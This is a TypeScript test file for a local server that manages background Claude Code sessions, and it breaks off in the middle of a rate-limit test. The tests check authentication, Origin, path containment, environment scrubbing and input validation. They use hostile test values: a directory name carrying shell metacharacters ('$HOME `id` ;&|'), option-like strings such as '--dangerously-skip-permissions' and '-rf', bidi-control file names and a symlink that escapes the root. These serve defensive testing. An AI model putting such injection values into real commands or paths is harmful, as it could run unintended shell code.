// Spawn, stop and remove, through the real HTTP server and its /api/* checks,
// with a fake command runner, so no test ever runs `claude`. Made-up sessions
// only.
import { createContextLimitStore, type ContextLimitStore } from './contextLimits.js';
import { HandoffModeStore } from './handoffMode.js';
import { execFile } from 'node:child_process';
import { chmod, mkdir, mkdtemp, realpath, rm, symlink, unlink, writeFile } from 'node:fs/promises';
import { request as httpRequest, type IncomingHttpHeaders } from 'node:http';
import { tmpdir } from 'node:os';
import path, { join } from 'node:path';
import { promisify } from 'node:util';
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest';
import { WebSocket } from 'ws';
import { createAgentsSource, type AgentRow, type AgentsResult } from '../index/agents.js';
import type { Indexer } from '../index/index.js';
import {
  removePath,
  resumePath,
  LEAD_ROLE_BRIEF,
  SPAWN_PATH,
  stopPath,
  WORK_PATH,
  CONTEXT_LIMITS_PATH,
  HANDOFF_MODE_PATH,
  HANDOFF_THREAD_PATH,
  WS_PATH,
  type IndexSnapshot,
  type ServerMessage,
  type SessionSummary,
} from '../shared/protocol.js';
import {
  DEFAULT_MAX_CONCURRENT_COMMANDS,
  firstLine,
  launchOf,
  MAX_PROMPT_LENGTH,
  parseBackgrounded,
  parseCopyNote,
  addedFolderRefusal,
  CommandSlots,
  createResumeRunner,
  resumeArgs,
  shellQuote,
  spawnArgs,
  spawnPrompt,
  RateWindow,
  SpawnLimiter,
  trustHint,
  untrustedAttachments,
  untrustedLine,
  validateSpawnRequest,
  withSessionWork,
  type ActionOptions,
} from './actions.js';
import type { CommandOptions, CommandResult, RunCommand } from './command.js';
import type { RunningServer } from './index.js';
import { startServerWithInternals } from './server.js';
import { SessionLaunches } from './sessionLaunches.js';
import { createWorkStore, emptyChoices, modelProblem, type WorkStore } from './work.js';
import { pitwallOrigin, proofFor } from '../test/proof.js';

const TOKEN = 'pitwall-test-token-0123456789abcdefghijklmnop';

// ---------------------------------------------------------------- fixtures

let tmp: string;
/** The root pitwall watches, as a realpath, as the snapshot carries it. */
let root: string;
let repo: string;
let outside: string;
let webRoot: string;
/** Directories under the root whose names have a bidi override and a C1 control (W81). */
let bidiDir: string;
let c1Dir: string;
/** A second directory under the root, for a symlink that's swapped to it. */
let otherDir: string;

beforeAll(async () => {
  tmp = await realpath(await mkdtemp(join(tmpdir(), 'pitwall-test-actions-')));
  root = join(tmp, 'root');
  repo = join(root, 'repo');
  outside = join(tmp, 'outside');
  webRoot = join(tmp, 'web');
  await mkdir(join(repo, 'packages', 'worker'), { recursive: true });
  await mkdir(join(root, "it's a dir"), { recursive: true });
  // W87: one that single quotes carry the same way in every shell, and one they don't.
  await mkdir(join(root, SPECIAL_DIR), { recursive: true });
  await mkdir(join(root, 'back\\slash'), { recursive: true });
  await mkdir(outside, { recursive: true });
  await mkdir(webRoot, { recursive: true });
  await writeFile(join(webRoot, 'index.html'), '<!doctype html><title>pitwall</title>');
  await writeFile(join(repo, 'README.md'), 'not a directory');
  await symlink(outside, join(root, 'escape'));
  await symlink(join(repo, 'packages'), join(root, 'alias'));
  bidiDir = join(root, 'safe\u202eexe.txt');
  c1Dir = join(root, 'csi\u009b2J');
  otherDir = join(root, 'other');
  for (const dir of [bidiDir, c1Dir, otherDir]) await mkdir(dir, { recursive: true });
  // A plain name that leads to one with a bidi override.
  await symlink(bidiDir, join(root, 'bidi-link'));
});

afterAll(async () => {
  await rm(tmp, { recursive: true, force: true });
});

const BG_ID = '11111111-1111-4111-8111-111111111111';
const INTERACTIVE_ID = '22222222-2222-4222-8222-222222222222';
const NO_SHORT_ID = '33333333-3333-4333-8333-333333333333';
const BAD_SHORT_ID = '44444444-4444-4444-8444-444444444444';
/** Ended interactive sessions (W66): one that can be resumed, and ones whose directory has gone or moved. */
const ENDED_ID = '66666666-6666-4666-8666-666666666666';
const ENDED_OTHER_ID = '77777777-7777-4777-8777-777777777777';
const ENDED_MISSING_ID = '88888888-8888-4888-8888-888888888888';
const ENDED_GONE_ID = 'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa';
const ENDED_ESCAPE_ID = 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb';
const ENDED_QUOTED_ID = 'cccccccc-cccc-4ccc-8ccc-cccccccccccc';
/** A directory name with a space and characters shells treat specially, but no `'` or `\\` (W87). */
const SPECIAL_DIR = 'a dir $HOME `id` ;&|';
/** Ended sessions some W81 tests add to the snapshot. */
const ENDED_LINK_ID = '12345678-1234-4234-8234-123456789abc';
const ENDED_BIDI_ID = 'eeeeeeee-eeee-4eee-8eee-eeeeeeeeeeee';
const ENDED_C1_ID = 'ffffffff-ffff-4fff-8fff-ffffffffffff';

function session(overrides: Partial<SessionSummary> & Pick<SessionSummary, 'sessionId'>): SessionSummary {
  return {
    name: 'pitwall-test-a',
    kind: 'background',
    cwd: repo,
    alive: true,
    startedAt: '2026-10-16T00:00:00.000Z',
    stale: false,
    finished: false,
    transcript: 'missing',
    ...overrides,
  };
}

/** An ended interactive session, as the index lists one (SessionSummary.ended). */
function ended(sessionId: string, cwd: string, overrides: Partial<SessionSummary> = {}): SessionSummary {
  return session({ sessionId, kind: 'interactive', name: `worker-${sessionId.slice(0, 8)}`, cwd, alive: false, finished: true, ended: true, transcript: 'ok', ...overrides });
}

function snapshot(): IndexSnapshot {
  return {
    generatedAt: '2026-10-16T00:00:00.000Z',
    roots: [root],
    groups: [
      {
        key: repo,
        label: 'repo',
        kind: 'git',
        root,
        sessions: [
          session({ sessionId: BG_ID, shortId: 'b3899da0', name: 'pitwall-test-bg' }),
          session({ sessionId: INTERACTIVE_ID, kind: 'interactive', name: 'pitwall-test-interactive', pid: 4242 }),
          session({ sessionId: NO_SHORT_ID, name: 'pitwall-test-no-short-id' }),
          session({ sessionId: BAD_SHORT_ID, shortId: '-h', name: 'pitwall-test-bad-short-id' }),
          ended(ENDED_ID, join(repo, 'packages', 'worker')),
          ended(ENDED_OTHER_ID, repo),
          ended(ENDED_MISSING_ID, join(repo, 'removed-worktree'), { cwdMissing: true }),
          // Gone since the poll, so the snapshot doesn't say so yet.
          ended(ENDED_GONE_ID, join(repo, 'gone-since')),
          ended(ENDED_ESCAPE_ID, join(root, 'escape')),
          ended(ENDED_QUOTED_ID, join(root, "it's a dir")),
        ],
      },
    ],
    source: { ok: true },
  };
}

/** snapshot(), with `extra` sessions in its group. */
function snapshotWith(...extra: SessionSummary[]): IndexSnapshot {
  const base = snapshot();
  base.groups[0]?.sessions.push(...extra);
  return base;
}

/** An index holding `latest`; `null` for one that hasn't finished its first poll. */
function fakeIndexer(latest: IndexSnapshot | null = snapshot()): Indexer {
  return {
    latest: () => latest ?? undefined,
    subscribe: () => () => {},
    conversation: async () => undefined,
    subagents: async () => undefined,
    subagentConversation: async () => undefined,
    pollSoon: vi.fn(),
    noteRestart: vi.fn(),
    noteStopped: vi.fn(),
    turnState: async () => 'unknown',
    runningSubagents: async () => undefined,
    stop: () => {},
  };
}

/** A stand-in for the fresh `claude agents --json --all` a resume reads first. It answers `result`, which a test can change. */
function fakeAgents(result: AgentsResult = { ok: true, rows: [] }) {
  const agents = {
    result,
    list: vi.fn(async () => agents.result),
  };
  return agents;
}

const agentRow = (sessionId: string, overrides: Partial<AgentRow> = {}): AgentRow => ({
  sessionId,
  name: 'pitwall-test-open-again',
  kind: 'interactive',
  cwd: repo,
  pid: 5151,
  startedAt: '2026-10-16T00:00:00.000Z',
  ...overrides,
});

interface Call {
  file: string;
  args: readonly string[];
  options: CommandOptions;
}

/** A runner that records each call and answers with `answer`, or the next of `answers`. */
function fakeRunner(...answers: CommandResult[]): RunCommand & { calls: Call[] } {
  const calls: Call[] = [];
  let next = 0;
  const run = vi.fn(async (file: string, args: readonly string[], options: CommandOptions) => {
    calls.push({ file, args, options });
    const answer = answers[Math.min(next, answers.length - 1)];
    next += 1;
    if (!answer) throw new Error('no answer');
    return answer;
  });
  return Object.assign(run, { calls });
}

const exited = (code: number, stdout = '', stderr = ''): CommandResult => ({ kind: 'exited', code, stdout, stderr });
const backgrounded = (id = 'c0ffee12', name = 'pitwall-test-spawn') => exited(0, `backgrounded · ${id} · ${name}\n`);
/** What `claude --resume <id> --bg` prints (spike 006, finding 2). */
const resumedOutput = (id = '66666666') =>
  exited(0, `backgrounded · ${id} (idle — send a prompt to start)\n  claude attach ${id}\n  claude logs ${id}\n  claude stop ${id}\n`);
/** What it prints when the session is open in another Claude Code process (finding 5). */
const copyOutput = (copy = 'ee8a7a26', original = '66666666') =>
  exited(
    0,
    `backgrounded · ${copy} (idle — send a prompt to start)\n`,
    `note: session ${original} is open in another Claude Code process, so this started a copy as ${copy}. The original conversation is unchanged.\n`,
  );

// ---------------------------------------------------------------- clients

const running: RunningServer[] = [];

afterEach(async () => {
  await Promise.all(running.splice(0).map((server) => server.close()));
});

interface Started {
  server: RunningServer;
  apiKey: string;
  run: ReturnType<typeof fakeRunner>;
}

async function start(run = fakeRunner(backgrounded()), actions: ActionOptions = {}, indexer: Indexer = fakeIndexer()): Promise<Started> {
  // A fake agents source by default, so no test can reach the real `claude agents`.
  const server = await startServerWithInternals({ indexer, token: TOKEN, webRoot, port: 0 }, { actions: { pluginDir: false, run, env: {}, agents: fakeAgents(), ...actions } });
  running.push(server);
  return { server, apiKey: await apiKeyOf(server.port), run };
}

interface HttpResult {
  status: number;
  headers: IncomingHttpHeaders;
  body: string;
  json: unknown;
}

function post(port: number, path: string, body: string | undefined, headers: Record<string, string>): Promise<HttpResult> {
  return new Promise((resolve, reject) => {
    const req = httpRequest({ host: '127.0.0.1', port, path, method: 'POST', headers, agent: false }, (res) => {
      let text = '';
      res.setEncoding('utf8');
      res.on('data', (chunk: string) => (text += chunk));
      res.on('end', () => {
        let json: unknown;
        try {
          json = JSON.parse(text);
        } catch {
          json = undefined;
        }
        resolve({ status: res.statusCode ?? 0, headers: res.headers, body: text, json });
      });
    });
    req.on('error', reject);
    req.end(body);
  });
}

const origin = (port: number) => `http://127.0.0.1:${port}`;

/** POSTs as the web UI does: the apiKey, this server's Origin and a JSON body. */
function postAsPage(started: Started, path: string, body?: unknown): Promise<HttpResult> {
  return post(started.server.port, path, body === undefined ? undefined : JSON.stringify(body), {
    authorization: `Bearer ${started.apiKey}`,
    origin: origin(started.server.port),
    ...(body === undefined ? {} : { 'content-type': 'application/json' }),
  });
}

const spawnAsPage = (started: Started, body: unknown) => postAsPage(started, SPAWN_PATH, body);

/** The apiKey, from W8's challenge-response handshake. */
async function apiKeyOf(port: number): Promise<string> {
  const ws = new WebSocket(`ws://127.0.0.1:${port}${WS_PATH}`, { origin: origin(port) });
  const messages: ServerMessage[] = [];
  const waiters: ((message: ServerMessage) => void)[] = [];
  ws.on('message', (data) => {
    const message = JSON.parse(String(data)) as ServerMessage;
    const waiter = waiters.shift();
    if (waiter) waiter(message);
    else messages.push(message);
  });
  const next = () => {
    const queued = messages.shift();
    return queued ? Promise.resolve(queued) : new Promise<ServerMessage>((resolve) => waiters.push(resolve));
  };
  const challenge = await next();
  if (challenge.type !== 'challenge') throw new Error(`expected a challenge, got ${challenge.type}`);
  const proof = proofFor(TOKEN, challenge.nonce, pitwallOrigin(port));
  ws.send(JSON.stringify({ type: 'auth', proof }));
  const reply = await next();
  ws.close();
  if (reply.type !== 'authenticated') throw new Error(`expected authenticated, got ${reply.type}`);
  return reply.apiKey;
}

const valid = () => ({ cwd: repo, prompt: 'Reply with: ready', name: 'pitwall-test-spawn', model: 'haiku' });

// ---------------------------------------------------------------- tests

describe('the action routes: credentials', () => {
  const paths = () => [SPAWN_PATH, stopPath(BG_ID), removePath(BG_ID), resumePath(ENDED_ID)];

  it('refuse the raw token, even from this Origin, without running anything', async () => {
    const started = await start();
    for (const path of paths()) {
      const res = await post(started.server.port, path, JSON.stringify(valid()), {
        authorization: `Bearer ${TOKEN}`,
        origin: origin(started.server.port),
        'content-type': 'application/json',
      });
      expect(res.status, path).toBe(403);
    }
    expect(started.run.calls).toEqual([]);
  });

  it('refuse the apiKey without this Origin, or with another one', async () => {
    const started = await start();
    for (const path of paths()) {
      for (const value of [undefined, 'http://evil.example', `http://localhost:${started.server.port}`]) {
        const headers: Record<string, string> = { authorization: `Bearer ${started.apiKey}`, 'content-type': 'application/json' };
        if (value !== undefined) headers.origin = value;
        expect((await post(started.server.port, path, JSON.stringify(valid()), headers)).status, `${path} ${value}`).toBe(403);
      }
    }
    expect(started.run.calls).toEqual([]);
  });

  it('refuse no credential, or a wrong one, with 401', async () => {
    const started = await start();
    for (const path of paths()) {
      for (const authorization of [undefined, 'Bearer wrong']) {
        const headers: Record<string, string> = { origin: origin(started.server.port), 'content-type': 'application/json' };
        if (authorization) headers.authorization = authorization;
        expect((await post(started.server.port, path, JSON.stringify(valid()), headers)).status).toBe(401);
      }
    }
    expect(started.run.calls).toEqual([]);
  });

  it('let the apiKey with this Origin through', async () => {
    const started = await start(fakeRunner(backgrounded(), exited(0), exited(0), resumedOutput()));
    expect((await spawnAsPage(started, valid())).status).toBe(201);
    expect((await postAsPage(started, stopPath(BG_ID))).status).toBe(200);
    expect((await postAsPage(started, removePath(BG_ID))).status).toBe(200);
    expect((await postAsPage(started, resumePath(ENDED_ID))).status).toBe(200);
    expect(started.run.calls).toHaveLength(4);
  });
});

describe('spawn: validation', () => {
  async function expect400(body: unknown, error?: RegExp) {
    const started = await start();
    const res = await spawnAsPage(started, body);
    expect(res.status, JSON.stringify(body)).toBe(400);
    expect(res.json).toMatchObject({ ok: false, error: expect.any(String) });
    if (error) expect((res.json as { error: string }).error).toMatch(error);
    expect(started.run.calls).toEqual([]);
  }

  it('refuses a body that is not a JSON object', async () => {
    for (const body of [null, [], 'text', 42]) await expect400(body, /JSON object/);
  });

  it('refuses invalid JSON with 400, a body that is not JSON with 415, and a huge body with 413', async () => {
    const started = await start();
    const headers = { authorization: `Bearer ${started.apiKey}`, origin: origin(started.server.port) };
    const bad = await post(started.server.port, SPAWN_PATH, '{"cwd":', { ...headers, 'content-type': 'application/json' });
    expect([bad.status, bad.json]).toEqual([400, { ok: false, error: "The body isn't valid JSON." }]);
    const text = await post(started.server.port, SPAWN_PATH, JSON.stringify(valid()), { ...headers, 'content-type': 'text/plain' });
    expect(text.status).toBe(415);
    const form = await post(started.server.port, SPAWN_PATH, 'cwd=/', { ...headers, 'content-type': 'application/x-www-form-urlencoded' });
    expect(form.status).toBe(415);
    const huge = await post(started.server.port, SPAWN_PATH, JSON.stringify({ ...valid(), prompt: 'x'.repeat(200_000) }), {
      ...headers,
      'content-type': 'application/json',
    });
    expect(huge.status).toBe(413);
    expect(started.run.calls).toEqual([]);
  });

  it('requires a prompt of 1 to 16,384 characters that is not blank and has no NUL', async () => {
    const { prompt: _, ...noPrompt } = valid();
    await expect400(noPrompt, /prompt is required/);
    await expect400({ ...valid(), prompt: '' }, /prompt is required/);
    await expect400({ ...valid(), prompt: '  \n\t ' }, /prompt is required/);
    await expect400({ ...valid(), prompt: 42 }, /prompt is required/);
    await expect400({ ...valid(), prompt: 'x'.repeat(MAX_PROMPT_LENGTH + 1) }, /at most 16384/);
    await expect400({ ...valid(), prompt: 'a\u0000b' }, /NUL/);

    const started = await start();
    expect((await spawnAsPage(started, { ...valid(), prompt: 'x'.repeat(MAX_PROMPT_LENGTH) })).status).toBe(201);
  });

  // Never with a real claude: these prompts are exactly the ones that could run `claude update` or `claude logout`.
  it('refuses a prompt that is just the name of a claude command, without running anything', async () => {
    for (const prompt of ['logout', 'update', ' Upgrade\n', 'purge', 'rm', 'agents', 'rc']) {
      await expect400({ ...valid(), prompt }, /that's the name of a claude command/);
    }
    const started = await start();
    expect((await spawnAsPage(started, { ...valid(), prompt: 'update the README' })).status).toBe(201);
    expect(started.run.calls.at(-1)?.args.at(-1)).toBe('update the README');
  });

  it("refuses a name outside the contract's characters, over 64, or that could read as an option", async () => {
    for (const name of ['a;b', 'a/b', 'a$b', 'naïve', 'tab\there', 'x'.repeat(65), '-h', '--bg', ' leading', 'trailing ', '', 42, null]) {
      await expect400({ ...valid(), name }, /name/);
    }
  });

  it('accepts a name with letters, digits, spaces, ".", "_" and "-", up to 64', async () => {
    for (const name of ['pitwall-test-spawn', 'Fix the docs 2.0', '_private', '.dot', 'x'.repeat(64), 'a']) {
      const started = await start();
      const res = await spawnAsPage(started, { ...valid(), name });
      expect(res.status, name).toBe(201);
      expect(started.run.calls[0]?.args).toContain(name);
    }
  });

  it("refuses a model that isn't a Claude Code alias or full model name (W119)", async () => {
    for (const model of ['opus 4', '-x', 'sonnet[2m]', 'a/b', 'x'.repeat(40), 'claude-gpt-5', 'claude-opus', '', 7]) await expect400({ ...valid(), model }, /model must be a Claude Code model/);
  });

  it('refuses an effort Claude Code would ignore (W119)', async () => {
    for (const effort of ['ultracode', 'auto', 'High', '', 3, '--x']) await expect400({ ...valid(), effort }, /effort must be low, medium, high, xhigh or max/);
  });

  it('accepts aliases and full model names', async () => {
    for (const model of ['haiku', 'sonnet', 'opus', 'fable', 'best', 'opusplan', 'sonnet[1m]', 'default', 'claude-haiku-4-5', 'claude-haiku-4-5-20251001']) {
      const started = await start();
      expect((await spawnAsPage(started, { ...valid(), model })).status, model).toBe(201);
    }
  });

  it('requires an absolute cwd with no control characters', async () => {
    const { cwd: _, ...noCwd } = valid();
    await expect400(noCwd, /directory is required/);
    await expect400({ ...valid(), cwd: '' }, /directory is required/);
    await expect400({ ...valid(), cwd: 42 }, /directory is required/);
    await expect400({ ...valid(), cwd: 'root/repo' }, /absolute/);
    await expect400({ ...valid(), cwd: `${repo}\n` }, /control characters/);
    await expect400({ ...valid(), cwd: `/${'a'.repeat(5000)}` }, /too long/);
  });

  it('refuses a cwd with a C1 control or a bidi character, or one that leads to such a path, without running anything (W81)', async () => {
    // Directories that exist under the root, which ran before W81.
    await expect400({ ...valid(), cwd: bidiDir }, /contains control characters or bidi controls/);
    await expect400({ ...valid(), cwd: c1Dir }, /contains control characters or bidi controls/);
    for (const character of ['\u0085', '\u009b', '\u061c', '\u200e', '\u200f', '\u202a', '\u202e', '\u2066', '\u2069']) {
      await expect400({ ...valid(), cwd: join(repo, `a${character}b`) }, /contains control characters or bidi controls/);
    }
    await expect400({ ...valid(), cwd: join(root, 'bidi-link') }, /bidi-link leads to a path with control characters or bidi controls/);
  });

  it("refuses a cwd that doesn't exist, or isn't a directory", async () => {
    await expect400({ ...valid(), cwd: join(repo, 'missing') }, /doesn't exist/);
    await expect400({ ...valid(), cwd: join(repo, 'README.md', 'below') }, /doesn't exist/);
    await expect400({ ...valid(), cwd: join(repo, 'README.md') }, /isn't a directory/);
  });

  it('refuses a cwd outside the roots, including through .. and through a symlink under a root', async () => {
    await expect400({ ...valid(), cwd: outside }, /isn't under the root/);
    await expect400({ ...valid(), cwd: tmp }, /isn't under the root/);
    await expect400({ ...valid(), cwd: join(root, '..', 'outside') }, /isn't under the root/);
    await expect400({ ...valid(), cwd: join(root, 'escape') }, /isn't under the root/);
    await expect400({ ...valid(), cwd: `${root}-sibling` }, /doesn't exist|isn't under/);
  });

  it('runs in the realpath: the root itself, a subdirectory, or a symlink that stays under the root', async () => {
    const cases: [string, string][] = [
      [root, root],
      [join(repo, 'packages', 'worker'), join(repo, 'packages', 'worker')],
      [join(root, 'alias', 'worker'), join(repo, 'packages', 'worker')],
      [`${repo}/`, repo],
    ];
    for (const [cwd, real] of cases) {
      const started = await start();
      expect((await spawnAsPage(started, { ...valid(), cwd })).status, cwd).toBe(201);
      expect(started.run.calls[0]?.options.cwd).toBe(real);
    }
  });

  it('answers 503 before the first snapshot, since the roots are not known yet', async () => {
    const started = await start(fakeRunner(backgrounded()), {}, fakeIndexer(null));
    const res = await spawnAsPage(started, valid());
    expect(res.status).toBe(503);
    expect(started.run.calls).toEqual([]);
  });
});

describe('spawn: running claude --bg', () => {
  it('runs claude --bg with the name, the model and the prompt after --, in the directory', async () => {
    const started = await start();
    await spawnAsPage(started, valid());
    expect(started.run.calls).toHaveLength(1);
    const [call] = started.run.calls;
    expect(call?.file).toBe('claude');
    expect(call?.args).toEqual(['--bg', '--name', 'pitwall-test-spawn', '--model', 'haiku', '--', 'Reply with: ready']);
    expect(call?.options.cwd).toBe(repo);
    expect(call?.options.timeoutMs).toBe(30_000);
  });

  it('leaves out the name and model when they are not given, and keeps a prompt that starts with - as the prompt', async () => {
    const started = await start();
    await spawnAsPage(started, { cwd: repo, prompt: '--dangerously-skip-permissions' });
    expect(started.run.calls[0]?.args).toEqual(['--bg', '--', '--dangerously-skip-permissions']);
  });

  it('uses the configured claude binary', async () => {
    const started = await start(fakeRunner(backgrounded()), { claudeBin: '/opt/claude/bin/claude' });
    await spawnAsPage(started, valid());
    expect(started.run.calls[0]?.file).toBe('/opt/claude/bin/claude');
  });

  it('answers 201 with the short id and name from the backgrounded line', async () => {
    const started = await start(fakeRunner(backgrounded('b3899da0', 'pitwall-test-spawn')));
    const res = await spawnAsPage(started, valid());
    expect(res.status).toBe(201);
    expect(res.json).toEqual({ ok: true, shortId: 'b3899da0', name: 'pitwall-test-spawn' });
    expect(res.headers['cache-control']).toBe('no-store');
  });

  it('records the short id it started, for attach, and nothing for a spawn that failed', async () => {
    const spawned = { add: vi.fn() };
    const started = await start(fakeRunner(backgrounded('b3899da0', 'pitwall-test-spawn'), exited(1, '', 'boom\n')), { spawned });
    expect((await spawnAsPage(started, valid())).status).toBe(201);
    expect((await spawnAsPage(started, valid())).status).toBe(502);
    expect(spawned.add.mock.calls).toEqual([['b3899da0']]);
  });

  // The scrubber itself, name by name, is tested in command.test.ts.
  it("scrubs the environment through the shared scrubber: no PITWALL_*, npm's, the session's identity or the token reach claude", async () => {
    const env = {
      PATH: '/usr/bin',
      HOME: '/Users/example',
      PITWALL_TOKEN: TOKEN,
      PITWALL_HOME: '/tmp/p',
      npm_config_save_exact: 'true',
      INIT_CWD: '/x',
      CLAUDECODE: '1',
      CLAUDE_CODE_SESSION_ID: '99999999-9999-4999-8999-999999999999',
      CLAUDE_CODE_CHILD_SESSION: '1',
      COPIED: `Bearer ${TOKEN}`,
    };
    const started = await start(fakeRunner(backgrounded(), exited(0), exited(0), resumedOutput()), { env });
    await spawnAsPage(started, valid());
    await postAsPage(started, stopPath(BG_ID));
    await postAsPage(started, removePath(BG_ID));
    await postAsPage(started, resumePath(ENDED_ID));
    expect(started.run.calls).toHaveLength(4);
    for (const call of started.run.calls) {
      // Spawn and resume also set PWD to where they run; stop and remove run in the temp directory.
      const pwd = call.args[0] === '--resume' || call.args[0] === '--bg' ? { PWD: call.options.cwd } : {};
      expect(call.options.env).toEqual({ PATH: '/usr/bin', HOME: '/Users/example', ...pwd });
    }
  });

  it("sets PWD to the directory it runs in, the realpath, not pitwall's own", async () => {
    const started = await start(fakeRunner(backgrounded()), { env: { PATH: '/usr/bin', PWD: '/Users/example/pitwall' } });
    expect((await spawnAsPage(started, { ...valid(), cwd: join(root, 'alias', 'worker') })).status).toBe(201);
    expect(started.run.calls[0]?.options.env).toEqual({ PATH: '/usr/bin', PWD: join(repo, 'packages', 'worker') });
    expect(started.run.calls[0]?.options.env.PWD).toBe(started.run.calls[0]?.options.cwd);
  });

  it("answers 422 with Claude Code's message and a hint for an untrusted workspace, and never trusts it", async () => {
    const message = `Workspace not trusted. Run \`claude\` in ${repo} once and accept the trust prompt, then retry.\n`;
    const started = await start(fakeRunner(exited(1, '', message)));
    const res = await spawnAsPage(started, valid());
    expect(res.status).toBe(422);
    expect(res.json).toEqual({ ok: false, error: message.trim(), hint: `cd ${repo} && claude` });
    // One call, and it was the spawn: nothing ran to accept the trust prompt.
    expect(started.run.calls.map((call) => call.args[0])).toEqual(['--bg']);
  });

  it("answers 422 for an attachment's folder Claude Code doesn't trust, with the hint for pitwall's attachments folder, not the session's directory (W198)", async () => {
    const attachmentsFolder = join(tmpdir(), 'pitwall-test-home', 'attachments');
    const message = `Added folder not trusted: ${attachmentsFolder}/0123abcd. Leave out its --add-dir or, if you trust it, run \`claude\` there once and accept the trust prompt.\n`;
    const started = await start(fakeRunner(exited(1, '', message)), { attachmentsFolder });
    const res = await spawnAsPage(started, valid());
    expect(res.status).toBe(422);
    // A spawn with no attachments: the line isn't about pitwall's folder, so Claude Code's line alone (L4).
    expect(res.json).toEqual({ ok: false, error: message.trim() });
    expect(started.run.calls.map((call) => call.args[0])).toEqual(['--bg']);
    // Without the folder, Claude Code's line alone.
    const bare = await start(fakeRunner(exited(1, '', message)));
    expect((await spawnAsPage(bare, valid())).json).toEqual({ ok: false, error: message.trim() });
  });

  it('untrustedLine finds either refusal, says which, and keeps 500 characters (W198)', () => {
    expect(untrustedLine('x\n\u001b[31mWorkspace not trusted. Run `claude` in /a once.\u001b[0m')).toEqual({ line: 'Workspace not trusted. Run `claude` in /a once.', added: false });
    expect(untrustedLine('Added folder not trusted: /h/attachments/ab. Leave out its --add-dir.')).toEqual({ line: 'Added folder not trusted: /h/attachments/ab. Leave out its --add-dir.', added: true });
    expect(untrustedLine(`Added folder not trusted: /${'a'.repeat(700)}`)?.line).toHaveLength(500);
    expect(untrustedLine('Error: something else')).toBeUndefined();
  });

  it('untrustedAttachments names the folder and its command only when the folder is untrusted (W198)', async () => {
    expect(await untrustedAttachments('/h/attachments', async () => 'untrusted')).toEqual({ folder: '/h/attachments', hint: 'cd /h/attachments && claude' });
    expect(await untrustedAttachments("/h/it's", async () => 'untrusted')).toEqual({ folder: "/h/it's" });
    expect(await untrustedAttachments('/h/attachments', async () => 'trusted')).toBeUndefined();
    expect(await untrustedAttachments('/h/attachments', async () => 'unknown')).toBeUndefined();
  });

  it('quotes the hint so a shell runs it in exactly that directory', async () => {
    const dir = join(root, SPECIAL_DIR);
    const started = await start(fakeRunner(exited(1, '', `Workspace not trusted. Run \`claude\` in ${dir} once.`)));
    const res = await spawnAsPage(started, { ...valid(), cwd: dir });
    const { hint } = res.json as { hint: string };
    expect(hint).toBe(`cd '${dir}' && claude`);
    // The hint's cd, run by a real shell with pwd in place of claude.
    const { stdout } = await promisify(execFile)('/bin/sh', ['-c', hint.replace(/ && claude$/, ' && pwd')]);
    expect(stdout.trim()).toBe(dir);
  });

  it("gives no hint for a directory whose path has a ' or \\, which fish reads differently in single quotes, and Claude Code's line alone (W87)", async () => {
    for (const name of ["it's a dir", 'back\\slash']) {
      const dir = join(root, name);
      const line = `Workspace not trusted. Run \`claude\` in ${dir} once and accept the trust prompt, then retry.`;
      const started = await start(fakeRunner(exited(1, '', `${line}\n`)));
      const res = await spawnAsPage(started, { ...valid(), cwd: dir });
      expect(res.status, name).toBe(422);
      expect(res.json, name).toEqual({ ok: false, error: line });
      expect(started.run.calls.map((call) => call.args[0]), name).toEqual(['--bg']);
    }
  });

  it("answers 502 with Claude Code's first error line for any other failure", async () => {
    const started = await start(
      fakeRunner(
        exited(1, '', '\u001b[31mError: model "nope" not found\u001b[0m\n    at somewhere\n'),
        exited(2, 'Something went wrong on stdout\n', ''),
        exited(3),
      ),
    );
    const first = await spawnAsPage(started, valid());
    expect([first.status, first.json]).toEqual([502, { ok: false, error: 'Error: model "nope" not found' }]);
    const second = await spawnAsPage(started, valid());
    expect(second.json).toEqual({ ok: false, error: 'Something went wrong on stdout' });
    const third = await spawnAsPage(started, valid());
    expect(third.json).toEqual({ ok: false, error: 'claude --bg exited with code 3.' });
  });

  it('answers 502 when claude exits 0 without a backgrounded line, or with an id that is not safe', async () => {
    const started = await start(fakeRunner(exited(0, 'Started something\n'), exited(0, 'backgrounded · -rf · x\n')));
    const first = await spawnAsPage(started, valid());
    expect(first.status).toBe(502);
    expect((first.json as { error: string }).error).toMatch(/didn't report the new session's id: Started something/);
    expect((await spawnAsPage(started, valid())).status).toBe(502);
  });

  it("answers 502 when claude can't be run, and 504 when it times out", async () => {
    const started = await start(
      fakeRunner(
        { kind: 'failed', reason: 'not-found', message: 'claude was not found' },
        { kind: 'failed', reason: 'timeout', message: "didn't finish within 30s" },
      ),
    );
    const missing = await spawnAsPage(started, valid());
    expect([missing.status, missing.json]).toEqual([502, { ok: false, error: "Couldn't run claude: claude was not found." }]);
    const slow = await spawnAsPage(started, valid());
    expect(slow.status).toBe(504);
    expect((slow.json as { error: string }).error).toMatch(/may still appear/);
  });
});

describe('spawn: limits', () => {
  it('runs one spawn at a time, and answers 429 with Retry-After to another meanwhile', async () => {
    let release: (result: CommandResult) => void = () => {};
    const run = fakeRunner(backgrounded());
    const blocking: RunCommand & { calls: Call[] } = Object.assign(
      vi.fn(async (file: string, args: readonly string[], options: CommandOptions) => {
        blocking.calls.push({ file, args, options });
        if (blocking.calls.length === 1) return new Promise<CommandResult>((resolve) => (release = resolve));
        return run(file, args, options);
      }),
      { calls: [] as Call[] },
    );
    const started = await start(blocking);

    const first = spawnAsPage(started, valid());
    await vi.waitFor(() => expect(blocking.calls).toHaveLength(1));
    const second = await spawnAsPage(started, valid());
    expect(second.status).toBe(429);
    expect(second.headers['retry-after']).toBe('1');
    expect((second.json as { error: string }).error).toMatch(/still starting/);

    release(backgrounded('aaaa1111'));
    expect((await first).status).toBe(201);
    expect((await spawnAsPage(started, valid())).status).toBe(201);
    expect(blocking.calls).toHaveLength(2);
  });

  it('frees the slot when the runner fails', async () => {
    const started = await start(fakeRunner({ kind: 'failed', reason: 'timeout', message: 'x' }, backgrounded()));
    expect((await spawnAsPage(started, valid())).status).toBe(504);
    expect((await spawnAsPage(started, valid())).status).toBe(201);
  });

  it('starts at most 5 a minute by default, and not counting refused requests', async () => {
    let now = 1_000_000;
    const started = await start(fakeRunner(backgrounded()), { now: () => now });
    for (let i = 0; i < 3; i++) expect((await spawnAsPage(started, { ...valid(), name: 'bad;name' })).status).toBe(400);
